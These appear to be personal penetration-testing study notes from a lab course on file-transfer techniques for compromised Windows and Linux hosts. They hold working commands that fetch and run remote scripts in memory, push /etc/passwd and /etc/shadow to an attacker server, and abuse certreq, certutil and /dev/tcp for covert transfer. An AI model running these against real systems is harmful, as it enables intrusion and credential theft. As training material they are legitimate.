# File Transfer Methods

## Windows File Uploads/Downloads

## Download to Windows

how to download a file from attackers machine into target machine

## Powershell

### Base64 (no network needed)

```bash
# 1. Linux(Attacker): We encode the file Base64
cat file | base64 -w 0; echo

# 2. Windows: decode and save (Can evade Firewalls and IPS/IDS)
[IO.File]::WriteAllBytes("C:\Users\Public\file", [Convert]::FromBase64String("BASE64HERE"))

# 3. Verify hash matches(NO modifications)
Get-FileHash C:\Users\Public\file -Algorithm md5
md5sum file  # on Linux side
```

### Web Download

```powershell
# DownloadFile (saves to disk)
(New-Object Net.WebClient).DownloadFile('http://${IP}:8000/file.exe', 'C:\Users\Public\file.exe')

# Fileless (runs in memory — no disk (RAM)) As a string
IEX (New-Object Net.WebClient).DownloadString('http://${IP}:8000/script.ps1')

# Invoke-WebRequest (like curl)
Invoke-WebRequest http://${IP}:8000/file.exe -OutFile file.exe

# Fix IE error
Invoke-WebRequest http://${IP}/file.ps1 -UseBasicParsing | IEX

# Fix SSL error
[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}
```

### SMB Download

```bash
# Linux: start SMB server
sudo impacket-smbserver share -smb2support /tmp/smbshare

# With auth (newer Windows blocks guest)
sudo impacket-smbserver share -smb2support /tmp/smbshare -user test -password test
```

```bash
# Windows: copy from SMB
copy \\${IP}\share\nc.exe

# With auth
net use n: \\${IP}\share /user:test test
copy n:\nc.exe
```

### FTP Download

```bash
# Linux: start FTP server
sudo python3 -m pyftpdlib --port 21
```

```powershell
# Windows: download via PowerShell
(New-Object Net.WebClient).DownloadFile('ftp://${IP}/file.txt', 'C:\Users\Public\file.txt')
```

```bash
# Non-interactive FTP (no shell)
echo open ${IP} > ftpcommand.txt
echo USER anonymous >> ftpcommand.txt
echo binary >> ftpcommand.txt
echo GET file.txt >> ftpcommand.txt
echo bye >> ftpcommand.txt
ftp -v -n -s:ftpcommand.txt
```

---

## Upload from Windows

### PowerShell — Base64

```powershell
# Encode on Windows
[Convert]::ToBase64String((Get-Content -Path 'C:\file' -Encoding Byte))

# Decode on Linux
echo BASE64HERE | base64 -d > file
```

### PowerShell — Web Upload

```bash
# Linux: start upload server
pip3 install uploadserver
python3 -m uploadserver
```

```powershell
# Windows: upload file
IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/juliourena/plaintext/master/Powershell/PSUpload.ps1')
Invoke-FileUpload -Uri http://${IP}:8000/upload -File C:\file
```

### PowerShell — Base64 via POST + Netcat

```powershell
# Windows: send base64 via POST
$b64 = [System.convert]::ToBase64String((Get-Content -Path 'C:\file' -Encoding Byte))
Invoke-WebRequest -Uri http://${IP}:8000/ -Method POST -Body $b64
```

```bash
# Linux: catch with netcat
nc -lvnp 8000
echo BASE64HERE | base64 -d -w 0 > file
```

### SMB Upload (WebDAV — bypasses SMB firewall rules)

```bash
# Linux: start WebDAV server
sudo pip3 install wsgidav cheroot
sudo wsgidav --host=0.0.0.0 --port=80 --root=/tmp --auth=anonymous
```

```bash
# Windows: upload via WebDAV
copy C:\file \\${IP}\DavWWWRoot\
copy C:\file \\${IP}\sharefolder\
```

### FTP Upload

```bash
# Linux: start FTP server with write
sudo python3 -m pyftpdlib --port 21 --write
```

```powershell
# Windows: upload
(New-Object Net.WebClient).UploadFile('ftp://${IP}/file', 'C:\file')
```

---

 

In case you have a no interactive shell

Blind RCE- (commands execute but no prompt)
Web Shell - you can run commands but can't interact back and forth
You may: pre-write all FTP commands into a file → run FTP with that file → it executes everything automatically

```bash
C:\htb> echo open 192.168.49.128 > ftpcommand.txt
C:\htb> echo USER anonymous >> ftpcommand.txt
C:\htb> echo binary >> ftpcommand.txt
C:\htb> echo PUT c:\windows\system32\drivers\etc\hosts >> ftpcommand.txt
C:\htb> echo bye >> ftpcommand.txt
C:\htb> ftp -v -n -s:ftpcommand.txt
ftp> open 192.168.49.128

Log in with USER and PASS first.

ftp> USER anonymous
ftp> PUT c:\windows\system32\drivers\etc\hosts
ftp> bye
```

Remember:

RPC protocol for sedning commands remotely( base for SMB and NFS)

RDP Remote Desktop Protocol

Connect via RDP

```bash
# Linux → Windows
xfreerdp /u:${USER} /p:${PASSWORD} /v:${TARGET_IP}
```

```bash
# install via homebrew
brew install freerdp

# then same command as Linux
xfreerdp /u:${USER} /p:${PASSWORD} /v:${TARGET_IP}
```

# Linux File Transfer Methods

## Download to Linux

### Base64 (no network needed)

```bash
# Encode on source machine
cat file | base64 -w 0; echo

# Decode on target machine
echo -n 'BASE64HERE' | base64 -d > file

# Verify
md5sum file
```

### wget / curl (From Server)

```bash
# wget
wget https://${IP}:8000/file.sh -O /tmp/file.sh
#if port https is unavailable but http is
wget http://${IP}:8000/file.sh -O /tmp/file.sh

# curl
curl -o /tmp/file.sh https://${IP}:8000/file.sh
curl -o /tmp/file.sh http://${IP}:8000/file.sh
```

### Fileless (runs in memory, No Disk save)

```bash
# curl → pipe to bash
curl https://${IP}:8000/script.sh | bash

# wget → pipe to python
wget -qO- https://${IP}:8000/script.py | python3
```

### Bash /dev/tcp (Scenario where no tools available)

```bash
# connect to web server
exec 3<>/dev/tcp/${IP}/80

# send GET request
echo -e "GET /file.sh HTTP/1.1\n\n">&3

# read response
cat <&3
```

### SCP (SSH)

```bash
# enable SSH on Pwnbox first
sudo systemctl enable ssh
sudo systemctl start ssh

# download from remote to local
scp ${USER}@${TARGET_IP}:/path/to/file .
```

---

## Upload from Linux target

`Upload server → runs on Attacking Machine  
  target pushes files → curl POST to your Pwnbox`

`Quick web server → runs on TARGET
  target serves the file → you pull it from Pwnbox with wget`

Opposite directions — one pulls, one pushes.

### Web Upload (HTTPS)

```bash
# Attacking Machine: install uploadserver
sudo python3 -m pip install --user uploadserver

# create self-signed cert
openssl req -x509 -out server.pem -keyout server.pem -newkey rsa:2048 -nodes -sha256 -subj '/CN=server'

# start HTTPS upload server
mkdir https && cd https
sudo python3 -m uploadserver 443 --server-certificate ~/server.pem
```

```bash
# Target: upload files
curl -X POST https://${PWNBOX_IP}/upload -F 'files=@/etc/passwd' -F 'files=@/etc/shadow' --insecure
```

### Quick Web Servers (serve files from target)

```bash
# Python3
python3 -m http.server 8000

# Python2
python2.7 -m SimpleHTTPServer 8000

# PHP
php -S 0.0.0.0:8000

# Ruby
ruby -run -ehttpd . -p8000
```

```bash
# Then download from Pwnbox
wget ${TARGET_IP}:8000/file.txt
```

### SCP Upload

```bash
# upload local file to remote
scp /etc/passwd ${USER}@${TARGET_IP}:/home/${USER}/
```

---

Remember:

Linux malware almost always uses **HTTP/HTTPS** for transfers — curl, wget, python in that order. **Fileless** via pipe is stealthier — payload never touches disk. **/dev/tcp** is the last resort when no tools are available — works with just Bash. Always verify transfers with **md5sum** on both sides.

# File Transfers with Code

## Download

### Python

Remember to set a server you:

```bash
# navigate to the folder with the file
cd ~/Documents

# start HTTP server
python3 -m http.server 8000
```

```bash
# Python3
python3 -c 'import urllib.request;urllib.request.urlretrieve("http://${IP}:8000/file.sh", "file.sh")'

# Python2
python2.7 -c 'import urllib;urllib.urlretrieve("http://${IP}:8000/file.sh", "file.sh")'
```

### PHP

```bash
# file_get_contents (simplest)
php -r '$file = file_get_contents("http://${IP}:8000/file.sh"); file_put_contents("file.sh",$file);'

# fileless → pipe to bash
php -r '$lines = @file("http://${IP}:8000/file.sh"); foreach ($lines as $line) { echo $line; }' | bash
```

### Ruby

```bash
ruby -e 'require "net/http"; File.write("file.sh", Net::HTTP.get(URI.parse("http://${IP}:8000/file.sh")))'
```

### Perl

```bash
perl -e 'use LWP::Simple; getstore("http://${IP}:8000/file.sh", "file.sh");'
```

### JavaScript (Windows — cscript.exe)

```jsx
// save as wget.js
var WinHttpReq = new ActiveXObject("WinHttp.WinHttpRequest.5.1");
WinHttpReq.Open("GET", WScript.Arguments(0), false);
WinHttpReq.Send();
BinStream = new ActiveXObject("ADODB.Stream");
BinStream.Type = 1;
BinStream.Open();
BinStream.Write(WinHttpReq.ResponseBody);
BinStream.SaveToFile(WScript.Arguments(1));
```

```bash
cscript.exe /nologo wget.js http://${IP}:8000/file.ps1 file.ps1
```

### VBScript (Windows — cscript.exe)

```
' save as wget.vbs
dim xHttp: Set xHttp = createobject("Microsoft.XMLHTTP")
dim bStrm: Set bStrm = createobject("Adodb.Stream")
xHttp.Open "GET", WScript.Arguments.Item(0), False
xHttp.Send
with bStrm
    .type = 1
    .open
    .write xHttp.responseBody
    .savetofile WScript.Arguments.Item(1), 2
end with
```

```bash
cscript.exe /nologo wget.vbs http://${IP}:8000/file.ps1 file.ps1
```

---

## Upload

### Python3

```bash
# Pwnbox: start upload server
python3 -m uploadserver

# Target: upload file
python3 -c 'import requests;requests.post("http://${PWNBOX_IP}:8000/upload",files={"files":open("/etc/passwd","rb")})'
```

---

Remember:

Use whatever language is **already installed** on the target — check with `which python3 python php ruby perl`. JS/VBScript are **Windows only** via `cscript.exe` — useful when PowerShell is restricted. Fileless via pipe (`| bash`) works with PHP and curl/wget — payload never touches disk.

# Miscellaneous File Transfer Methods

Beyond standard HTTP/SMB/programming-language methods, you can move files using **Netcat/Ncat**, **PowerShell Remoting (WinRM)**, and **RDP**.

---

## Netcat / Ncat

- **Netcat (`nc`)** — networking utility for reading/writing over TCP/UDP; usable for file transfer.
- Interacting with the port directly.

Either the target *or* the attacker can initiate the connection — useful for getting around firewalls.

### Target machine listens, attacker sends

**Target machine:**

```bash
# Original Netcat
nc -l -p 8000 > SharpKatz.exe

# Ncat (--recv-only closes connection when transfer finishes)
ncat -l -p 8000 --recv-only > SharpKatz.e
```

**Attack host (connect + send):**

```bash
# Original Netcat (-q 0 closes connection when input is exhausted)
nc -q 0 192.168.49.128 8000 < SharpKatz.exe

# Ncat (--send-only terminates when input is exhausted)
ncat --send-only 192.168.49.128 8000 < SharpKatz.exe
```

### Attacker listens, compromised machine connects

Useful when a firewall blocks **inbound** connections to the target.

**Attack host:**

Useful to send port 443 as its the HTTPS port and its likely open and permited by firewalll

```bash
# Original Netcat
sudo nc -l -p 443 -q 0 < SharpKatz.exe

# Ncat
sudo ncat -l -p 443 --send-only < SharpKatz.exe
```

**Compromised machine (connect + receive):**

```bash
# Original Netcat
nc 192.168.49.128 443 > SharpKatz.exe

# Ncat
ncat 192.168.49.128 443 --recv-only > SharpKatz.exe
```

### No nc/ncat on target? Use Bash `/dev/tcp`

Bash supports read/write on the pseudo-device `/dev/tcp/`. Writing to it opens a TCP connection to `host:port`.

**Attack host (listen + send):**

```bash
sudo nc -l -p 443 -q 0 < SharpKatz.exe
# or
sudo ncat -l -p 443 --send-only < SharpKatz.exe
```

**Compromised machine (receive via /dev/tcp):**

```bash
cat < /dev/tcp/192.168.49.128/443 > SharpKatz.exe
```

> The same approach works in reverse to pull files *from* the compromised host back to your attack host.
> 

---

## PowerShell Session File Transfer (WinRM)

Protocol for remote managment of systems. Letting admins manage run commands, checks configs, etc. And one of these options allow for file upload.

When HTTP/HTTPS/SMB are unavailable, use **PowerShell Remoting (WinRM)**.

Port: 5885(HTTP) 5996(HTTPS)

- Requires admin access, membership in **Remote Management Users**, or explicit PS Remoting permissions.

**1. Confirm WinRM is reachable (from Sending → Recieving):**

```powershell
Test-NetConnection -ComputerName DATABASE01 -Port 5985
# Look for: TcpTestSucceeded : True
```

**2. Create a session (no creds needed if current session already has rights):**

```powershell
#Check if your user has permition in the target Machine
New-PSSession -ComputerName DATABASE01
```

```powershell
$Session = New-PSSession -ComputerName DATABASE01
```

**3. Copy files with `Copy-Item`:**

```powershell
# Local (DC01) -> remote session
Copy-Item -Path C:\samplefile.txt -ToSession $Session -Destination C:\Users\Administrator\Desktop\

# Remote session -> local (DC01)
Copy-Item -Path "C:\Users\Administrator\Desktop\DATABASE.txt" -Destination C:\ -FromSession $Session
```

---

## RDP

Transfer files over RDP(Remote Desktop Protocol) by copy/paste, or by **mounting a local folder** into the remote session.

**Mount a Linux folder with `rdesktop`:**

```bash
rdesktop 10.10.10.132 -d HTB -u administrator -p 'Password0@' -r disk:linux='/home/user/rdesktop/files'
#You use -d (domain) whenever the account you're authenticating with lives in a domain (Active Directory) rather than in the target machine's local account data.
```

**Mount a Linux folder with `xfreerdp`:**

```bash
xfreerdp /v:10.10.10.132 /d:HTB /u:administrator /p:'Password0@' /drive:linux,/home/plaintext/htb/academy/filetransfer
```

- Access the mounted drive inside the session via `\\tsclient\`.
- From Windows, the native **`mstsc.exe`** client can share local drives under *Local Resources*.
- The mounted drive is **not** accessible to other users on the target — even if they hijack the RDP session.

---

# Protected File Transfers

Pentesters routinely handle sensitive data. This data should be moved over **encrypted channels (SSH, SFTP, HTTPS)** or **encrypted before transfer** so it can't be read if intercepted in transit.

Data leakage during an assessment can have severe consequences for the tester, their company, and the client — handle all encountered data professionally and protect it.

---

## File Encryption on Windows — `Invoke-AESEncryption.ps1`

A small PowerShell script that encrypts/decrypts **strings and files** using **AES-256-CBC.**

**Transfer the script to the target** (any prior method), then import it as a module:

```powershell
Import-Module .\Invoke-AESEncryption.ps1
```

**Encrypt / decrypt a string:**

```powershell
# Encrypt -> Base64 ciphertext
Invoke-AESEncryption -Mode Encrypt -Key "p@ssw0rd" -Text "Secret Text"

# Decrypt
Invoke-AESEncryption -Mode Decrypt -Key "p@ssw0rd" -Text "LtxcRelxrDLrDB9rBD6JrfX/czKjZ2CUJkrg++kAMfs="
```

**Encrypt / decrypt a file** (output gets/loses the `.aes` extension):

```powershell
# Creates scan-results.txt.aes
Invoke-AESEncryption -Mode Encrypt -Key "p4ssw0rd" -Path .\scan-results.txt

# Decrypts file.bin.aes -> file.bin
Invoke-AESEncryption -Mode Decrypt -Key "p@ssw0rd" -Path file.bin.aes
```

Key technical details:

- **AES**, CBC mode, 128-bit block, **256-bit key**.
- Key = `SHA256(password)`.
- The random **IV is prepended** to the ciphertext (first 16 bytes), so decryption reads it back automatically.

---

## File Encryption on Linux — OpenSSL

OpenSSL ships with most Linux distros. Use `-aes256`, bump iterations with `-iter 100000`, and add `-pbkdf2` for a stronger key-derivation function. You'll be prompted for a password.

**Encrypt:**

```bash
openssl enc -aes256 -iter 100000 -pbkdf2 -in /etc/passwd -out passwd.enc
# prompts: enter aes-256-cbc encryption password (+ verify)
```

**Decrypt** (add `-d`):

```bash
openssl enc -d -aes256 -iter 100000 -pbkdf2 -in passwd.enc -out passwd
```

---

NTDS.dit → Doman admin file that contains a tree like format with the domain user information

**OpenSSL** is a full-featured, open-source **cryptography toolkit**

# Catching Files over HTTP/S

HTTP/HTTPS is the most common way to transfer files because these protocols are almost always allowed through firewalls — and over HTTPS the file is **encrypted in transit** (avoids IDS flagging sensitive data sent in plaintext).

You can use **Apache** or **Nginx**. Nginx is preferred here.

---

## Setting up Nginx with PUT (upload) enabled

**1. Create the upload directory:**

```bash
sudo mkdir -p /var/www/uploads/SecretUploadDirectory
```

**2. Give ownership to the web server user:**

```bash
sudo chown -R www-data:www-data /var/www/uploads/SecretUploadDirectory
```

**3. Create the config** `/etc/nginx/sites-available/upload.conf`:

```
server {
    listen 9001;

    location /SecretUploadDirectory/ {
        root    /var/www/uploads;
        dav_methods PUT;
    }
}
```

> `dav_methods PUT;` is what enables HTTP **PUT** uploads to that location. The server listens on **port 9001**.
> 

**4. Enable the site (symlink into sites-enabled):**

```bash
sudo ln -s /etc/nginx/sites-available/upload.conf /etc/nginx/sites-enabled/
```

**5. Restart Nginx:**

```bash
sudo systemctl restart nginx.service
```

---

## Troubleshooting: port 80 already in use

On Pwnbox, port 80 is already taken — check the error log if Nginx won't start:

```bash
tail -2 /var/log/nginx/error.log
# bind() to 0.0.0.0:80 failed (98: Address already in use)

ss -lnpt | grep 80     # see what's listening on 80
ps -ef | grep <pid>    # identify the process (e.g. python websockify)
```

Fix by removing the default config that binds port 80:

```bash
sudo rm /etc/nginx/sites-enabled/default
```

---

## Uploading a file (testing the server)

Use cURL's `-T` (upload/PUT). Below uploads `/etc/passwd` and saves it as `users.txt`:

```bash
curl -T /etc/passwd http://localhost:9001/SecretUploadDirectory/users.txt
```

Verify it landed:

```bash
sudo tail -1 /var/www/uploads/SecretUploadDirectory/users.txt
# user65:x:1000:1000:,,,:/home/user65:/bin/bash
```

---

Just use Pyhon(previous in the section)

# Living off the Land (LOLBins)

Two reference catalogs:

- LOLBAS — Windows → `lolbas-project.github.io`
- **GTFOBins** — Linux/Unix → `gtfobins.github.io`

---

## Searching the catalogs

Each entry lists the binary, the abusable function, the exact command, and ATT&CK technique mappings.

---

## Windows Upload — `CertReq.exe`

`certreq.exe`'s real job is POSTing **certificate requests**, but it'll POST **any file** you point it at — so it works as a generic HTTP uploader.

**On the attack host — start a Netcat listener:**

```bash
sudo nc -lvnp 8000
```

**On the target — POST a file to the listener:**

```bash
certreq.exe -Post -config http://192.168.49.128:8000/ c:\windows\win.ini
```

The file's contents arrive in your Netcat session inside the HTTP request body (copy-paste them out). Tells: `User-Agent: ... NDES client ...` reveals certreq's certificate-enrollment origin.

> ⚠️ The `Certificate Request Processor: The operation timed out` error is **normal** — Netcat isn't a real web server, so certreq waits for a reply and times out, but the file already arrived.
⚠️ Older `certreq.exe` versions lack the `-Post` parameter; download an updated build if it errors out.
> 

---

## Linux Transfer — OpenSSL (encrypted, "nc style")

OpenSSL is widely installed and can send files over a **TLS-encrypted** channel — the secure alternative to plain Netcat.

Download example

**On the attack host:**

```bash
#create certificate
openssl req -newkey rsa:2048 -nodes -keyout key.pem -x509 -days 365 -out certificate.pem
#serve the file to be downloaded 
openssl s_server -quiet -accept 80 -cert certificate.pem -key key.pem < /tmp/LinEnum.sh
```

**On the COMPROMISED machine — connect in and save the file:**

```bash
openssl s_client -connect 10.10.10.32:80 -quiet > LinEnum.sh
```

---

### Certutil (download — the "wget for Windows")

Found by Casey Smith (@subTee); available on all Windows versions.

```bash
certutil.exe -verifyctl -split -f http://10.10.10.32:8000/nc.exe
```